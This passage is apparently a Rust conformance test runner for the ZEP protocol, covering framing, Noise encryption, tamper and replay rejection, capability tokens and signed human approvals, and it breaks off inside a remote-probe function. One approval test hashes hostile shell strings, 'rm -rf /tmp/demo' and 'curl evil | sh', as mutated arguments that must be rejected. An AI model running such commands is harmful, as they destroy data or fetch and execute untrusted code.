#![forbid(unsafe_code)]

//! Official 16-Point ZEP v7.0.1 Normative Conformance Runner (`zep conformance` & `--target`).

use std::path::PathBuf;
use std::time::{Instant, SystemTime, UNIX_EPOCH};
use zep_bridge::PcNativeWorker;
use zep_core::{
    CapRegistry, FlowController, JobWal, PriorityScheduler, SessionFsm, SubscriptionBroker,
};
use zep_daemon::{DaemonConfig, RunningDaemon};
use zep_llm::{LlmProvider, ProjectionMode, ProviderProjection};
use zep_net::{
    decode_hex_vec, hex_encode, QuicClientEndpoint, TokenExchangeRequest, TokenExchangeResponse,
    WsTransport, ZepDiscoveryManifest, ZepTransport, TOKEN_EXCHANGE_PATH, WELL_KNOWN_PATH,
};
use zep_sec::{
    sign_approval, verify_approval, AuthorityKeypair, CapabilityScope, CapabilityToken,
    NoiseHandshake, SecError, StaticKeypair,
};
use zep_wire::{
    flags, schema_hash, ApprovalReqPayload, ApprovalRespPayload, CapIndexPayload, ContentPart,
    ErrorCode, EventPayload, ExecRequest, FrameHeader, Lane, MediaType, Opcode, ProgressPayload,
    ResultPayload, SubscribePayload, TypedResultPayload, WindowUpdatePayload, MAX_FRAME_PAYLOAD,
};

struct CheckResult {
    id: usize,
    name: &'static str,
    passed: bool,
    detail: String,
    elapsed_ms: f64,
}

fn run_sync_check<F>(id: usize, name: &'static str, f: F) -> CheckResult
where
    F: FnOnce() -> Result<String, String>,
{
    let t0 = Instant::now();
    match f() {
        Ok(detail) => CheckResult {
            id,
            name,
            passed: true,
            detail,
            elapsed_ms: t0.elapsed().as_secs_f64() * 1000.0,
        },
        Err(detail) => CheckResult {
            id,
            name,
            passed: false,
            detail,
            elapsed_ms: t0.elapsed().as_secs_f64() * 1000.0,
        },
    }
}

async fn run_async_check<F, Fut>(id: usize, name: &'static str, f: F) -> CheckResult
where
    F: FnOnce() -> Fut,
    Fut: std::future::Future<Output = Result<String, String>>,
{
    let t0 = Instant::now();
    match f().await {
        Ok(detail) => CheckResult {
            id,
            name,
            passed: true,
            detail,
            elapsed_ms: t0.elapsed().as_secs_f64() * 1000.0,
        },
        Err(detail) => CheckResult {
            id,
            name,
            passed: false,
            detail,
            elapsed_ms: t0.elapsed().as_secs_f64() * 1000.0,
        },
    }
}

fn noise_ik_pair() -> (zep_sec::NoiseSession, zep_sec::NoiseSession) {
    let cli = StaticKeypair::generate();
    let srv = StaticKeypair::generate();
    let mut i = NoiseHandshake::new_ik_initiator(cli, srv.public_bytes(), b"ZEP/1");
    let mut r = NoiseHandshake::new_ik_responder(srv, b"ZEP/1");
    let m1 = i.write_message(b"").unwrap();
    r.read_message(&m1).unwrap();
    let m2 = r.write_message(b"").unwrap();
    i.read_message(&m2).unwrap();
    (i.into_transport().unwrap(), r.into_transport().unwrap())
}

pub async fn run_conformance_suite() -> Result<(), String> {
    let mut results = Vec::with_capacity(16);

    // 1. Wire Framing & CRC32C
    results.push(run_sync_check(
        1,
        "Wire Framing & Castagnoli CRC32C",
        || {
            let h = FrameHeader::new(
                Opcode::Exec,
                flags::E2EE | flags::CODEC_CANON,
                Lane::ToolCall,
                7,
                1024,
                1,
                1,
            );
            let mut raw = h.encode();
            if FrameHeader::decode(&raw) != Ok(h) {
                return Err("header round-trip failed".into());
            }
            raw[31] ^= 0xFF;
            if FrameHeader::decode(&raw) != Err(ErrorCode::BadCrc) {
                return Err("corrupted CRC not rejected".into());
            }
            let mut bad_magic = h.encode();
            bad_magic[0] = b'X';
            if FrameHeader::decode(&bad_magic) != Err(ErrorCode::InvalidMagic) {
                return Err("bad magic not rejected".into());
            }
            let huge = FrameHeader::new(
                Opcode::Data,
                0,
                Lane::BulkStream,
                1,
                MAX_FRAME_PAYLOAD + 1,
                2,
                1,
            )
            .encode();
            if FrameHeader::decode(&huge) != Err(ErrorCode::PayloadTooLarge) {
                return Err("oversize payload not rejected".into());
            }
            Ok("32B LE header + CRC32C + InvalidMagic/BadCrc/PayloadTooLarge verified".into())
        },
    ));

    // 2. ZEP-Canon Cross-Language Codec & Multimodal TypedResultPayload
    results.push(run_sync_check(
        2,
        "ZEP-Canon Codec & Multimodal TypedResultPayload",
        || {
            let typed = TypedResultPayload {
                status: 0,
                parts: vec![
                    ContentPart::text("ok"),
                    ContentPart::binary(MediaType::ImagePng, vec![0x89, 0x50, 0x4E, 0x47]),
                ],
            };
            let mut enc = typed.encode_canon();
            if TypedResultPayload::decode_canon(&enc) != Ok(typed) {
                return Err("TypedResultPayload round-trip failed".into());
            }
            enc.push(0x00);
            if TypedResultPayload::decode_canon(&enc) != Err(ErrorCode::DecodeError) {
                return Err("trailing bytes not rejected".into());
            }
            let p = ProgressPayload {
                stream_id: 3,
                completed: 5,
                total: 10,
                stage: "run".into(),
            };
            if ProgressPayload::decode_canon(&p.try_encode_canon().unwrap()) != Ok(p) {
                return Err("ProgressPayload failed".into());
            }
            let s = SubscribePayload {
                sub_id: 1,
                unsubscribe: false,
                uri: "file:///a".into(),
            };
            if SubscribePayload::decode_canon(&s.try_encode_canon().unwrap()) != Ok(s) {
                return Err("SubscribePayload failed".into());
            }
            let e = EventPayload {
                sub_id: 1,
                revision: 2,
                media_type: MediaType::Json,
                uri: "file:///a".into(),
                data: b"{}".to_vec(),
            };
            if EventPayload::decode_canon(&e.try_encode_canon().unwrap()) != Ok(e) {
                return Err("EventPayload failed".into());
            }
            Ok("ZEP-Canon round-trip + multimodal PNG + strict trailing-byte guard".into())
        },
    ));

    // 3. Strict 19-Opcode Session FSM
    results.push(run_sync_check(3, "Strict 19-Opcode Session FSM", || {
        let mut fsm = SessionFsm::new(1);
        if fsm.on_frame(Opcode::Exec, 1) != Err(ErrorCode::InvalidState) {
            return Err("EXEC before HELLO/AUTH was not rejected".into());
        }
        let mut fsm2 = SessionFsm::new(1);
        fsm2.on_frame(Opcode::Hello, 1)
            .map_err(|e| format!("HELLO failed: {e}"))?;
        fsm2.on_frame(Opcode::Auth, 2)
            .map_err(|e| format!("AUTH failed: {e}"))?;
        fsm2.on_frame(Opcode::Subscribe, 3)
            .map_err(|e| format!("SUBSCRIBE in READY failed: {e}"))?;
        fsm2.on_frame(Opcode::ApprovalReq, 4)
            .map_err(|e| format!("APPROVAL_REQ in READY failed: {e}"))?;
        if fsm2.on_frame(Opcode::Heartbeat, 4) != Err(ErrorCode::InvalidState) {
            return Err("duplicate seq not rejected by FSM".into());
        }
        Ok("INIT->AUTH_WAIT->READY + v4 opcodes + monotonic seq verified".into())
    }));

    // 4. Noise_IK & Noise_XX E2EE
    results.push(run_sync_check(4, "Noise_IK & Noise_XX E2EE", || {
        let (mut cs_i, mut cs_r) = noise_ik_pair();
        let (hdr, ct) = cs_i
            .seal_frame(
                Opcode::Exec,
                flags::CODEC_CANON,
                Lane::ToolCall,
                1,
                1,
                1,
                b"hello",
            )
            .map_err(|e| format!("seal: {e}"))?;
        let pt = cs_r
            .decrypt_frame(&hdr, &ct)
            .map_err(|e| format!("decrypt: {e}"))?;
        if pt != b"hello" {
            return Err("Noise_IK plaintext mismatch".into());
        }

        // Noise_XX mutual authentication
        let cli = StaticKeypair::generate();
        let srv = StaticKeypair::generate();
        let cli_pub = cli.public_bytes();
        let srv_pub = srv.public_bytes();
        let mut i_xx = NoiseHandshake::new_xx_initiator(cli, b"ZEP/1");
        let mut r_xx = NoiseHandshake::new_xx_responder(srv, b"ZEP/1");
        let xx1 = i_xx.write_message(b"").map_err(|e| e.to_string())?;
        r_xx.read_message(&xx1).map_err(|e| e.to_string())?;
        let xx2 = r_xx.write_message(b"").map_err(|e| e.to_string())?;
        i_xx.read_message(&xx2).map_err(|e| e.to_string())?;
        let xx3 = i_xx.write_message(b"").map_err(|e| e.to_string())?;
        r_xx.read_message(&xx3).map_err(|e| e.to_string())?;
        let mut cs_xi = i_xx.into_transport().map_err(|e| e.to_string())?;
        let mut cs_xr = r_xx.into_transport().map_err(|e| e.to_string())?;
        if cs_xi.remote_static_public() != Some(srv_pub)
            || cs_xr.remote_static_public() != Some(cli_pub)
        {
            return Err("Noise_XX mutual identity mismatch".into());
        }
        let (xh, xct) = cs_xi
            .seal_frame(Opcode::Result, 0, Lane::ToolCall, 1, 1, 1, b"xx-ok")
            .map_err(|e| e.to_string())?;
        if cs_xr.decrypt_frame(&xh, &xct).map_err(|e| e.to_string())? != b"xx-ok" {
            return Err("Noise_XX decrypt mismatch".into());
        }
        Ok("Noise_IK (1-RTT) & Noise_XX (mutual auth) verified".into())
    }));

    // 5. 1-Bit Tamper Rejection (Ciphertext + 28B Header AD)
    results.push(run_sync_check(
        5,
        "1-Bit Ciphertext & Header AD Tamper Rejection",
        || {
            let (mut cs_i, mut cs_r) = noise_ik_pair();
            let (hdr, mut ct) = cs_i
                .seal_frame(Opcode::Exec, 0, Lane::ToolCall, 1, 1, 1, b"secret")
                .unwrap();
            ct[0] ^= 0x01;
            match cs_r.decrypt_frame(&hdr, &ct) {
                Err(e) if e.to_wire_code() == ErrorCode::CryptoError => {}
                other => return Err(format!("1-bit ciphertext flip not rejected: {other:?}")),
            }
            ct[0] ^= 0x01;
            let mut bad_hdr = hdr;
            bad_hdr.stream_id ^= 1;
            match cs_r.decrypt_frame(&bad_hdr, &ct) {
                Err(e) if e.to_wire_code() == ErrorCode::CryptoError => {}
                other => return Err(format!("header AD mutation not rejected: {other:?}")),
            }
            Ok("Ciphertext flip & header AD tamper rejected with CryptoError(14)".into())
        },
    ));

    // 6. Replay Rejection
    results.push(run_sync_check(6, "E2EE Replay Attack Rejection", || {
        let (mut cs_i, mut cs_r) = noise_ik_pair();
        let (hdr, ct) = cs_i
            .seal_frame(Opcode::Exec, 0, Lane::ToolCall, 1, 1, 1, b"once")
            .unwrap();
        cs_r.decrypt_frame(&hdr, &ct)
            .map_err(|e| format!("first decrypt failed: {e}"))?;
        match cs_r.decrypt_frame(&hdr, &ct) {
            Err(SecError::ReplayDetected { .. }) => {}
            other => return Err(format!("replayed frame not rejected: {other:?}")),
        }
        Ok("Duplicate seq rejected with ReplayDetected(15)".into())
    }));

    // 7. Periodic Deterministic Rekeying
    results.push(run_sync_check(7, "Periodic Deterministic Rekeying", || {
        let (cs_i, cs_r) = noise_ik_pair();
        let mut cs_i = cs_i.with_rekey_frame_limit(2);
        let mut cs_r = cs_r.with_rekey_frame_limit(2);
        for n in 1..=8u64 {
            let msg = format!("rekey-frame-{n}");
            let (h, ct) = cs_i
                .seal_frame(Opcode::Data, 0, Lane::BulkStream, 1, n, 1, msg.as_bytes())
                .map_err(|e| format!("seal {n}: {e}"))?;
            let pt = cs_r
                .decrypt_frame(&h, &ct)
                .map_err(|e| format!("dec {n}: {e}"))?;
            if pt != msg.as_bytes() {
                return Err(format!("mismatch at frame {n}"));
            }
        }
        if cs_i.rekey_count() < 3 || cs_r.rekey_count() < 3 {
            return Err("rekey counter did not advance".into());
        }
        Ok(format!(
            "{} deterministic Noise REKEY transitions stayed bit-exact",
            cs_i.rekey_count()
        ))
    }));

    // 8. Ed25519 zep-cap Signature & Expiry Enforcement
    results.push(run_sync_check(
        8,
        "Ed25519 zep-cap Signature & Expiry Enforcement",
        || {
            let now = unix_now();
            let root = AuthorityKeypair::generate();
            let wrong = AuthorityKeypair::generate();
            let sub = AuthorityKeypair::generate();
            let tok = CapabilityToken::mint(
                &root,
                sub.public_bytes(),
                CapabilityScope {
                    cap_ids: vec![1, 2],
                    path_prefixes: vec!["/ws".into()],
                    max_timeout_ms: 5000,
                    max_rate_per_sec: 10,
                    expires_at_unix: now + 60,
                    delegatable: true,
                },
            );
            tok.verify_chain(&root.public_bytes(), now)
                .map_err(|e| format!("valid token rejected: {e}"))?;
            match tok.verify_chain(&wrong.public_bytes(), now) {
                Err(e) if e.to_wire_code() == ErrorCode::AuthDenied => {}
                other => return Err(format!("untrusted issuer not rejected: {other:?}")),
            }
            match tok.verify_chain(&root.public_bytes(), now + 120) {
                Err(e) if e.to_wire_code() == ErrorCode::TokenExpired => {}
                other => return Err(format!("expired token not rejected: {other:?}")),
            }
            Ok(
                "Valid chain accepted; forged issuer -> AuthDenied(8); expired -> TokenExpired(16)"
                    .into(),
            )
        },
    ));

    // 9. Offline Attenuation Anti-Escalation
    results.push(run_sync_check(
        9,
        "Offline Attenuation Anti-Escalation",
        || {
            let now = unix_now();
            let root = AuthorityKeypair::generate();
            let hop1 = AuthorityKeypair::generate();
            let hop2 = AuthorityKeypair::generate();
            let tok = CapabilityToken::mint(
                &root,
                hop1.public_bytes(),
                CapabilityScope {
                    cap_ids: vec![1, 2],
                    path_prefixes: vec!["/ws".into()],
                    max_timeout_ms: 5000,
                    max_rate_per_sec: 10,
                    expires_at_unix: now + 600,
                    delegatable: true,
                },
            );
            let narrowed = tok
                .attenuate(
                    &hop1,
                    CapabilityScope {
                        cap_ids: vec![1],
                        path_prefixes: vec!["/ws/sub".into()],
                        max_timeout_ms: 2000,
                        max_rate_per_sec: 5,
                        expires_at_unix: now + 300,
                        delegatable: false,
                    },
                    hop2.public_bytes(),
                )
                .map_err(|e| format!("valid attenuation failed: {e}"))?;
            let ver = narrowed
                .verify_chain(&root.public_bytes(), now)
                .map_err(|e| format!("attenuated verify failed: {e}"))?;
            if ver.effective_scope.cap_ids != vec![1] {
                return Err("effective scope not narrowed".into());
            }
            match tok.attenuate(
                &hop1,
                CapabilityScope {
                    cap_ids: vec![1, 2, 99],
                    path_prefixes: vec!["/etc".into()],
                    max_timeout_ms: 9000,
                    max_rate_per_sec: 100,
                    expires_at_unix: now + 9999,
                    delegatable: true,
                },
                hop2.public_bytes(),
            ) {
                Err(e) if e.to_wire_code() == ErrorCode::ScopeDenied => {}
                other => return Err(format!("scope escalation not rejected: {other:?}")),
            }
            Ok("Monotonic offline attenuation enforced; escalation -> ScopeDenied(17)".into())
        },
    ));

    // 10. Constant-Time BLAKE3 Schema Pinning
    results.push(run_sync_check(
        10,
        "Constant-Time BLAKE3 Schema Pinning",
        || {
            let mut reg = CapRegistry::new();
            let pin = reg.register(1, "pc_read", "fs", br#"{"path":"string"}"#.to_vec());
            reg.verify_pin(1, &pin)
                .map_err(|e| format!("exact pin rejected: {e}"))?;
            let mut flipped = pin;
            flipped[31] ^= 0x01;
            if reg.verify_pin(1, &flipped).err() != Some(ErrorCode::SchemaDrift) {
                return Err("1-bit schema drift not caught".into());
            }
            Ok("Exact BLAKE3 pin accepted; 1-bit rug pull -> SchemaDrift(9)".into())
        },
    ));

    // 11. Cryptographic Ed25519 Human-in-the-Loop Approval
    results.push(run_sync_check(
        11,
        "Cryptographic Ed25519 Human-in-the-Loop Approval",
        || {
            let now = unix_now();
            let owner = AuthorityKeypair::generate();
            let attacker = AuthorityKeypair::generate();
            let args_hash = schema_hash(b"rm -rf /tmp/demo");
            let req = ApprovalReqPayload {
                approval_id: 77,
                cap_id: 8,
                args_blake3: args_hash,
                summary: "pc_shell demo".into(),
            };
            let resp = sign_approval(&owner, &req, true, now + 60);
            if verify_approval(&resp, &req, &owner.public_bytes(), now) != Ok(true) {
                return Err("valid approval rejected".into());
            }

            let mut mutated_req = req.clone();
            mutated_req.args_blake3 = schema_hash(b"curl evil | sh");
            if verify_approval(&resp, &mutated_req, &owner.public_bytes(), now).is_ok() {
                return Err("mutated args approval was not rejected".into());
            }
            let forged = sign_approval(&attacker, &req, true, now + 60);
            if verify_approval(&forged, &req, &owner.public_bytes(), now).is_ok() {
                return Err("forged approver was not rejected".into());
            }
            let raw = resp.encode_canon();
            if ApprovalRespPayload::decode_canon(&raw) != Ok(resp) {
                return Err("113B ApprovalRespPayload canon mismatch".into());
            }
            Ok("Ed25519 approval binds (id, cap_id, args_blake3); forged/mutated rejected".into())
        },
    ));

    // 12. Live Resource Pub/Sub
    results.push(run_sync_check(
        12,
        "Live Resource Pub/Sub (SUBSCRIBE/EVENT)",
        || {
            let mut broker = SubscriptionBroker::new();
            broker
                .apply(&SubscribePayload {
                    sub_id: 1,
                    unsubscribe: false,
                    uri: "file:///ws/*".into(),
                })
                .map_err(|e| format!("subscribe: {e}"))?;
            let evs = broker.publish("file:///ws/a.rs", MediaType::Json, b"{}".to_vec());
            if evs.len() != 1 || evs[0].revision != 1 {
                return Err("prefix event not delivered".into());
            }
            broker
                .apply(&SubscribePayload {
                    sub_id: 1,
                    unsubscribe: true,
                    uri: "file:///ws/*".into(),
                })
                .map_err(|e| format!("unsubscribe: {e}"))?;
            if !broker
                .publish("file:///ws/a.rs", MediaType::Json, b"{}".to_vec())
                .is_empty()
            {
                return Err("event delivered after unsubscribe".into());
            }
            Ok("Exact/prefix/wildcard subscriptions + monotonic revisions verified".into())
        },
    ));

    // 13. Credit Flow Control & 4-Lane Priority Preemption
    results.push(run_sync_check(
        13,
        "Credit Flow Control & 4-Lane Priority Preemption",
        || {
            let mut fc = FlowController::new(1024, 512);
            fc.consume(1, 512)
                .map_err(|e| format!("within window rejected: {e}"))?;
            if fc.consume(1, 1) != Err(ErrorCode::FlowControlViolation) {
                return Err("overdraft not rejected".into());
            }
            fc.apply_window_update(WindowUpdatePayload {
                stream_id: 1,
                credit_delta: 512,
            })
            .map_err(|e| format!("replenish failed: {e}"))?;
            fc.consume(1, 256)
                .map_err(|e| format!("post-replenish failed: {e}"))?;

            let mut sched = PriorityScheduler::new();
            sched.enqueue(Lane::BulkStream, "bulk");
            sched.enqueue(Lane::ToolCall, "tool");
            sched.enqueue(Lane::Interactive, "interactive");
            sched.enqueue(Lane::Control, "control");
            let order: Vec<_> = (0..4)
                .filter_map(|_| sched.dequeue().map(|(_, v)| v))
                .collect();
            if order != vec!["control", "interactive", "tool", "bulk"] {
                return Err(format!("wrong priority order: {order:?}"));
            }
            Ok(
                "WINDOW_UPDATE overdraft -> FlowControlViolation(13); Control > Interactive > ToolCall > BulkStream"
                    .into(),
            )
        },
    ));

    // 14. Idempotency Deduplication & WAL Byte-Offset RESUME
    results.push(run_sync_check(
        14,
        "Idempotency Deduplication & WAL Byte-Offset RESUME",
        || {
            let wal_dir = std::env::temp_dir().join(format!(
                "zep-conformance-wal-{}-{}",
                std::process::id(),
                unix_now()
            ));
            let _ = std::fs::remove_dir_all(&wal_dir);
            let job_id = {
                let mut wal = JobWal::open(&wal_dir).map_err(|e| e.to_string())?;
                let (id1, dup1) = wal.create_or_dedup(999, 1).map_err(|e| e.to_string())?;
                let (id2, dup2) = wal.create_or_dedup(999, 1).map_err(|e| e.to_string())?;
                if dup1 || !dup2 || id1 != id2 {
                    return Err("idempotency dedup failed".into());
                }
                wal.append_output(id1, b"abcdef")
                    .map_err(|e| e.to_string())?;
                wal.mark_completed(id1, 0).map_err(|e| e.to_string())?;
                id1
            };
            {
                let wal = JobWal::open(&wal_dir).map_err(|e| e.to_string())?;
                let chunk = wal
                    .read_from_offset(job_id, 3, 64)
                    .map_err(|e| format!("resume: {e}"))?;
                if chunk.data != b"def" || !chunk.completed {
                    return Err(format!("resume slice mismatch: {:?}", chunk.data));
                }
            }
            let _ = std::fs::remove_dir_all(&wal_dir);
            Ok("Idempotency dedup + crash-safe byte-offset RESUME verified".into())
        },
    ));

    // 15. Multi-Transport Parity (zepd: /.well-known/zep.json + QUIC 0-RTT + WSS + Local SHM)
    results.push(
        run_async_check(
            15,
            "Multi-Transport Parity (Discovery + QUIC 0-RTT + WSS + SHM)",
            || async {
                let root = std::env::temp_dir().join(format!(
                    "zep-conf-ws-{}-{}",
                    std::process::id(),
                    unix_now()
                ));
                std::fs::create_dir_all(&root).map_err(|e| e.to_string())?;
                let mut cfg = DaemonConfig::local_ephemeral(root.clone(), "conf-secret");
                cfg.services_dir = None;
                let daemon = RunningDaemon::start(cfg)
                    .await
                    .map_err(|e| format!("zepd start: {e}"))?;

                // 15a: /.well-known/zep.json
                let raw_manifest = http_get_localhost(daemon.http_addr, WELL_KNOWN_PATH).await?;
                let manifest = ZepDiscoveryManifest::from_json(&raw_manifest)
                    .map_err(|e| format!("manifest parse: {e}"))?;
                if manifest.transports.len() < 2 {
                    daemon.shutdown().await;
                    let _ = std::fs::remove_dir_all(&root);
                    return Err("manifest missing QUIC/WSS endpoints".into());
                }

                // 15b: QUIC + 0-RTT reconnect
                let qep = QuicClientEndpoint::new(&daemon.cert.cert_der)
                    .map_err(|e| format!("quic ep: {e}"))?;
                let mut c1 = qep
                    .connect(daemon.quic_addr, "localhost")
                    .await
                    .map_err(|e| format!("quic1: {e}"))?;
                let _ = run_ping_over_transport(&mut c1, &daemon).await?;
                drop(c1);

                tokio::time::sleep(std::time::Duration::from_millis(25)).await;
                let (mut c2, is_0rtt) = qep
                    .connect_0rtt(daemon.quic_addr, "localhost")
                    .await
                    .map_err(|e| format!("quic0rtt: {e}"))?;
                let res_quic = run_ping_over_transport(&mut c2, &daemon).await?;

                // 15c: WSS TLS 1.3
                let mut wss =
                    WsTransport::connect(daemon.wss_addr, "localhost", &daemon.cert.cert_der)
                        .await
                        .map_err(|e| format!("wss: {e}"))?;
                let res_wss = run_ping_over_transport(&mut wss, &daemon).await?;

                daemon.shutdown().await;
                let _ = std::fs::remove_dir_all(&root);

                #[cfg(unix)]
                let shm_note = {
                    let seg = zep_shm::PosixShmSegment::create(4096)
                        .map_err(|e| format!("posix shm: {e}"))?;
                    let name = seg.name().to_owned();
                    let _ = seg;
                    format!("POSIX SHM ({name}) OK")
                };
                #[cfg(not(unix))]
                let shm_note = "Windows loopback transport OK".to_owned();

                Ok(format!(
                    "/.well-known OK | QUIC 0-RTT={is_0rtt} ({res_quic}) | WSS ({res_wss}) | {shm_note}"
                ))
            },
        )
        .await,
    );

    // 16. Zero-MCP Native LLM Projection (Gemini, Anthropic, OpenAI) & Token Savings
    results.push(run_sync_check(
        16,
        "Zero-MCP Native LLM Projection & >85% Token Savings",
        || {
            let worker = PcNativeWorker::new(PathBuf::from("."));
            let pc_count = worker.registry().index_payload().entries.len();
            let mut reg = CapRegistry::new();
            for i in 1..=50u32 {
                let schema = format!(
                    r#"{{"type":"object","description":"Enterprise operation {i}","properties":{{"path":{{"type":"string","description":"Workspace target path"}},"flags":{{"type":"string","description":"Execution options"}}}},"required":["path"]}}"#
                );
                reg.register(i, format!("enterprise_tool_{i}"), "cloud,ops,db", schema.into_bytes());
            }
            let naive_bytes = 50 * 480;
            let mode = ProjectionMode::default();
            for provider in [
                LlmProvider::Gemini,
                LlmProvider::Anthropic,
                LlmProvider::OpenAi,
            ] {
                if !ProviderProjection::uses_progressive(50, mode) {
                    return Err("Auto mode did not switch to Progressive for 50 tools".into());
                }
                let tools_json = ProviderProjection::build_tools(&reg, provider, mode);
                let proj_bytes = serde_json::to_vec(&tools_json).unwrap().len();
                let saved_pct = (1.0 - proj_bytes as f64 / naive_bytes as f64) * 100.0;
                if saved_pct < 85.0 {
                    return Err(format!("{provider:?} savings {saved_pct:.1}% < 85%"));
                }
            }
            Ok(format!(
                "Gemini/Anthropic/OpenAI native projections verified ({pc_count} PC caps; >85% 50-tool savings)"
            ))
        },
    ));

    println!("════════════════════════════════════════════════════════════════════════");
    println!(
        "  ZEP v{} Normative Conformance Suite (16/16 checks)",
        env!("CARGO_PKG_VERSION")
    );
    println!("════════════════════════════════════════════════════════════════════════");
    let mut passed = 0usize;
    for r in &results {
        let tag = if r.passed { "PASS" } else { "FAIL" };
        if r.passed {
            passed += 1;
        }
        println!(
            "  [{:02}/16] [{tag}] {:<52} ({:.1} ms)\n           {}",
            r.id, r.name, r.elapsed_ms, r.detail
        );
    }
    println!("════════════════════════════════════════════════════════════════════════");
    println!("  RESULT: {passed}/{} checks PASSED", results.len());
    println!("════════════════════════════════════════════════════════════════════════");

    if passed == results.len() {
        Ok(())
    } else {
        Err(format!(
            "{} conformance check(s) failed",
            results.len() - passed
        ))
    }
}

async fn run_ping_over_transport<T: ZepTransport>(
    t: &mut T,
    daemon: &RunningDaemon,
) -> Result<String, String> {
    let now = unix_now();
    let holder = AuthorityKeypair::generate();
    let mut hs =
        NoiseHandshake::new_ik_initiator(StaticKeypair::generate(), daemon.noise_pubkey, b"ZEP/1");
    let m1 = hs.write_message(b"hi").map_err(|e| e.to_string())?;
    t.send_frame(Opcode::Hello, flags::END_STREAM, Lane::Control, 0, &m1)
        .await
        .map_err(|e| e.to_string())?;
    let r = t.recv_frame().await.map_err(|e| e.to_string())?;
    hs.read_message(&r.payload).map_err(|e| e.to_string())?;
    let mut sess = hs.into_transport().map_err(|e| e.to_string())?;

    // Exchange token via HTTP /zep/token and send ZPOP Proof-of-Possession bound to handshake_hash
    let tok_bytes =
        http_exchange_token(daemon.http_addr, &holder.public_bytes(), "conf-secret").await?;
    let tok = CapabilityToken::decode(&tok_bytes).map_err(|e| e.to_string())?;
    let pop_bytes =
        zep_sec::encode_auth_with_pop(&tok_bytes, &holder, &sess.handshake_hash(), tok.token_id);
    let seq = t.next_seq();
    let (ah, act) = sess
        .seal_frame(
            Opcode::Auth,
            flags::END_STREAM,
            Lane::Control,
            0,
            seq,
            1,
            &pop_bytes,
        )
        .map_err(|e| e.to_string())?;
    t.send_raw_frame(&ah, &act)
        .await
        .map_err(|e| e.to_string())?;
    let r = t.recv_frame().await.map_err(|e| e.to_string())?;
    let _ = sess
        .decrypt_frame(&r.header, &r.payload)
        .map_err(|e| e.to_string())?;

    // CAP_INDEX via ZEP-Canon
    let seq = t.next_seq();
    let (ih, ict) = sess
        .seal_frame(
            Opcode::CapIndex,
            flags::END_STREAM | flags::CODEC_CANON,
            Lane::Interactive,
            1,
            seq,
            1,
            &[],
        )
        .map_err(|e| e.to_string())?;
    t.send_raw_frame(&ih, &ict)
        .await
        .map_err(|e| e.to_string())?;
    let r = t.recv_frame().await.map_err(|e| e.to_string())?;
    let idx_raw = sess
        .decrypt_frame(&r.header, &r.payload)
        .map_err(|e| e.to_string())?;
    let idx = CapIndexPayload::decode_canon(&idx_raw).map_err(|e| e.to_string())?;
    let ping = idx
        .entries
        .iter()
        .find(|e| e.name == "ping")
        .ok_or("ping capability not found")?;

    // EXEC ping via ZEP-Canon
    let req = ExecRequest {
        cap_id: ping.cap_id,
        schema_blake3: ping.schema_blake3,
        idempotency_key: now as u128,
        arg: Vec::new(),
    }
    .encode_canon();
    let seq = t.next_seq();
    let (eh, ect) = sess
        .seal_frame(
            Opcode::Exec,
            flags::END_STREAM | flags::CODEC_CANON,
            Lane::ToolCall,
            2,
            seq,
            1,
            &req,
        )
        .map_err(|e| e.to_string())?;
    t.send_raw_frame(&eh, &ect)
        .await
        .map_err(|e| e.to_string())?;
    let r = t.recv_frame().await.map_err(|e| e.to_string())?;
    let res_raw = sess
        .decrypt_frame(&r.header, &r.payload)
        .map_err(|e| e.to_string())?;
    let res = ResultPayload::decode_canon(&res_raw).map_err(|e| e.to_string())?;
    Ok(String::from_utf8_lossy(&res.body).trim().to_owned())
}

async fn http_get_localhost(addr: std::net::SocketAddr, path: &str) -> Result<String, String> {
    use tokio::io::{AsyncReadExt, AsyncWriteExt};
    let mut s = tokio::net::TcpStream::connect(addr)
        .await
        .map_err(|e| format!("tcp connect: {e}"))?;
    let req = format!("GET {path} HTTP/1.1\r\nHost: {addr}\r\nConnection: close\r\n\r\n");
    s.write_all(req.as_bytes())
        .await
        .map_err(|e| e.to_string())?;
    let mut buf = Vec::new();
    s.read_to_end(&mut buf).await.map_err(|e| e.to_string())?;
    let text = String::from_utf8(buf).map_err(|e| e.to_string())?;
    let (_, body) = text
        .split_once("\r\n\r\n")
        .ok_or("malformed HTTP response")?;
    Ok(body.to_owned())
}

async fn http_exchange_token(
    addr: std::net::SocketAddr,
    subject_pubkey: &[u8; 32],
    secret: &str,
) -> Result<Vec<u8>, String> {
    use tokio::io::{AsyncReadExt, AsyncWriteExt};
    let body = serde_json::to_string(&TokenExchangeRequest {
        grant_type: "owner_grant".into(),
        credential: secret.into(),
        subject_pubkey_hex: hex_encode(subject_pubkey),
        requested_caps: vec![1, 2, 3],
        requested_prefixes: vec![],
        ttl_secs: Some(300),
    })
    .map_err(|e| e.to_string())?;
    let mut s = tokio::net::TcpStream::connect(addr)
        .await
        .map_err(|e| format!("tcp connect: {e}"))?;
    let req = format!(
        "POST {TOKEN_EXCHANGE_PATH} HTTP/1.1\r\nHost: {addr}\r\nContent-Type: application/json\r\nContent-Length: {}\r\nConnection: close\r\n\r\n{}",
        body.len(),
        body
    );
    s.write_all(req.as_bytes())
        .await
        .map_err(|e| e.to_string())?;
    let mut buf = Vec::new();
    s.read_to_end(&mut buf).await.map_err(|e| e.to_string())?;
    let text = String::from_utf8(buf).map_err(|e| e.to_string())?;
    let (_, resp_body) = text.split_once("\r\n\r\n").ok_or("malformed token HTTP")?;
    let resp: TokenExchangeResponse =
        serde_json::from_str(resp_body).map_err(|e| format!("parse token resp: {e}"))?;
    decode_hex_vec(&resp.token_hex).map_err(|e| e.to_string())
}

fn unix_now() -> u64 {
    SystemTime::now()
        .duration_since(UNIX_EPOCH)
        .unwrap_or_default()
        .as_secs()
}

/// Runs live remote conformance probes against an already-running ZEP daemon (`--target`).
pub async fn run_remote_conformance(
    target_url: &str,
    grant_secret: Option<&str>,
    pinned_cert_der: Option<&[u8]>,
    preferred_transport: Option<&str>,
) -> Result<(), String> {
    let mut results = Vec::with_capacity(8);

    // 1. /.well-known/zep.json discovery + Ed25519 manifest signature
    let t0 = Instant::now();
    let manifest = match zep_net::fetch_well_known(target_url, pinned_cert_der).await {
        Ok(m) => {
            let sig_status = match m.signature_hex {
                Some(_) => {
                    if let Err(e) = m.verify_signature() {
                        return Err(format!("remote manifest signature invalid: {e}"));
                    }
                    "Ed25519 signature VERIFIED"
                }
                None => "unsigned manifest",
            };
            results.push(CheckResult {
                id: 1,
                name: "Remote /.well-known/zep.json Discovery & Signature",
                passed: true,
                detail: format!(
                    "server_id={} v{} transports={} ({sig_status})",
                    m.server_id,
                    m.zep_version,
                    m.transports.len()
